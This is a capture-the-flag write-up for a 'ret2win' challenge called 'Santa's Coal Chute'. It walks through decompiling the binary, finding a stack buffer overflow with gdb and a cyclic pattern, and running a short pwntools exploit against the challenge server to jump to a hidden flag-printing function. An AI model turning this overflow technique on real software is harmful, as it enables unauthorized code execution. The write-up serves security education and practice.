### Santa's Coal Chute
---

In this binary exploitation challenge, we are given a binary.

```terminal
ldb33㉿kali $ file santas_chute   
santas_chute: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=517a93df33c81d6b6da966cfd18f45f73ca585b7, for GNU/Linux 3.2.0, with debug_info, not stripped
```

It is a 64-bit binary,  not stripped of symbols, and has debugging information, which is going to make our job figuring out how it works a lot easier.

```terminal
ldb33㉿kali $ checksec --file=santas_chute
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   47 Symbols        No    0               2               santas_chute
```

The file has NX protections (no execute) which means shellcode on the stack will not execute, so we cannot write a payload on the stack and redirect program flow to it. PIE (Position Independent Executable) is disabled, so addresses will stay the same between runs.

If we decompile the binary with Ghidra, we can see the main function.

```c
int main(void)

{
  setvbuf(stdout,(char *)0x0,2,0);
  setvbuf(stderr,(char *)0x0,2,0);
  request_present();
  puts("Goodbye!");
  return 0;
}
```

The main function calls `request_present()`, prints goodbye and exits. This is the `request_present` function:

```c
void request_present(void)

{
  char buffer [32];
  
  puts("HO. HO. HO.");
  puts("Santa\'s present line is open. Tell me what you want, little elf:");
  read(0,buffer,0x100);
  puts("Ha! The resistance gets COAL. The real list stays mine to keep.");
  return;
}
```

The program reads 256 (0x100) bytes into the 32-byte buffer, so we have an overflow of 224 bytes.

We also see a `santas_stash()` function that is not reachable from main, that opens and prints the flag.
So this is a "ret2win" challenge, where we need to use the buffer overflow to redirect the program flow to the `santas_stash()` function.

```c
void santas_stash(void)
{
  char *pcVar1;
  char acStack_a0 [128];
  char *local_20;
  FILE *local_18;
  
                    /* Unresolved local var: char[128] flag@[DW_OP_breg7(RSP): 0]
                       Unresolved local var: FILE * f@[DW_OP_breg7(RSP): +136] */
  local_18 = fopen("flag.txt","r");
  if (local_18 == (FILE *)0x0) {
                    /* Unresolved local var: char * e@[DW_OP_breg7(RSP): +128] */
    local_20 = getenv("FLAG");
    if (local_20 == (char *)0x0) {
      pcVar1 = "O24{flag_file_not_found}";
    }
    else {
      pcVar1 = local_20;
    }
    puts(pcVar1);
  }
  else {
    pcVar1 = fgets(acStack_a0,0x80,local_18);
    if (pcVar1 != (char *)0x0) {
      fputs(acStack_a0,stdout);
    }
    fclose(local_18);
  }
  fflush(stdout);
                    /* WARNING: Subroutine does not return */
  _exit(0);
}
```

Now we want to open the binary in gdb and set a breakpoint after the read to see what happens with our input.

```terminal
(gdb) disas request_present
Dump of assembler code for function request_present:
   0x0000000000401278 <+0>:     push   rbp
   0x0000000000401279 <+1>:     mov    rbp,rsp
   0x000000000040127c <+4>:     sub    rsp,0x20
   0x0000000000401280 <+8>:     mov    edi,0x402031
   0x0000000000401285 <+13>:    call   0x401050 <puts@plt>
   0x000000000040128a <+18>:    mov    edi,0x402040
   0x000000000040128f <+23>:    call   0x401050 <puts@plt>
   0x0000000000401294 <+28>:    lea    rax,[rbp-0x20]
   0x0000000000401298 <+32>:    mov    edx,0x100
   0x000000000040129d <+37>:    mov    rsi,rax
   0x00000000004012a0 <+40>:    mov    edi,0x0
   0x00000000004012a5 <+45>:    call   0x401080 <read@plt>
   0x00000000004012aa <+50>:    mov    edi,0x402088
   0x00000000004012af <+55>:    call   0x401050 <puts@plt>
   0x00000000004012b4 <+60>:    nop
   0x00000000004012b5 <+61>:    leave
   0x00000000004012b6 <+62>:    ret
```

Our goal is to overwrite the return address, so that we can jump to `santas_stash()`. Just before a ret instruction, the `rsp` register holds a pointer that points to the return address.
To figure out the offset from our input to overwrite the return address, we want to send a cyclic pattern as our input and set a breakpoint at the ret instruction (request_present+62). Then we can look at the value that the address in the rsp register points to. If that value is part of our cyclic pattern, we can compare it to the full pattern to figure out the offset.

We can generate a cyclic pattern with `msf-pattern_create`.

```terminal
ldb33㉿kali $ /usr/bin/msf-pattern_create -l 100        
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A
``` 

Then let's set the breakpoint and send the input.

```terminal
(gdb) b *request_present+62
Breakpoint 1 at 0x4012b6: file src/vuln.c, line 48.
(gdb) r
Starting program: /home/ldb33/outpost24/santas_coal_chute/santas_chute 
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/usr/lib/x86_64-linux-gnu/libthread_db.so.1".
HO. HO. HO.
Santa's present line is open. Tell me what you want, little elf:
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A
Ha! The resistance gets COAL. The real list stays mine to keep.

```

Now we can use the gdb command `x/s $rsp` to examine (x) the memory at the address contained in rsp ($rsp) and interpret it as a string (s).

```terminal
(gdb) x/s $rsp
0x7fffffffdc18: "b3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A\n\177"
```

We see part of our pattern is there, so we can take the first 4 bytes to find the offset with `msf-pattern_offset`.

```terminal
ldb33㉿kali $ /usr/bin/msf-pattern_offset -q  b3Ab          
[*] Exact match at offset 40
```
The offset is 40, so our payload will be 40 bytes of padding followed by our desired return address.

Since this binary has symbols and no PIE, we can find the address to `santas_stash()` with `nm` which is a tool that lists symbols from object files.

```terminal
ldb33㉿kali $ nm santas_chute | grep santas_stash
00000000004011b6 T santas_stash
```

The address is `0x4011b6`. We now have all the knowledge needed to write the exploit.

```python
from pwn import *

p = remote("coal-chute.samurai.nu", "1339")
p.recvuntil(b"Santa's present line is open. Tell me what you want, little elf:")

payload = b"A" * 40 + p64(0x4011b6)

p.sendline(payload)

print(p.recvall().decode())
```

Run the exploit and collect the flag.

```terminal
ldb33㉿kali $ python3 exploit_readup.py 
[+] Opening connection to coal-chute.samurai.nu on port 1339: Done
[+] Receiving all data: Done (106B)
[*] Closed connection to coal-chute.samurai.nu port 1339

Ha! The resistance gets COAL. The real list stays mine to keep.
O24{$m4Sh_th3_cHu7E_t@k3_b4ck_Chr!$tm4S}
```

Flag: `O24{$m4Sh_th3_cHu7E_t@k3_b4ck_Chr!$tm4S}`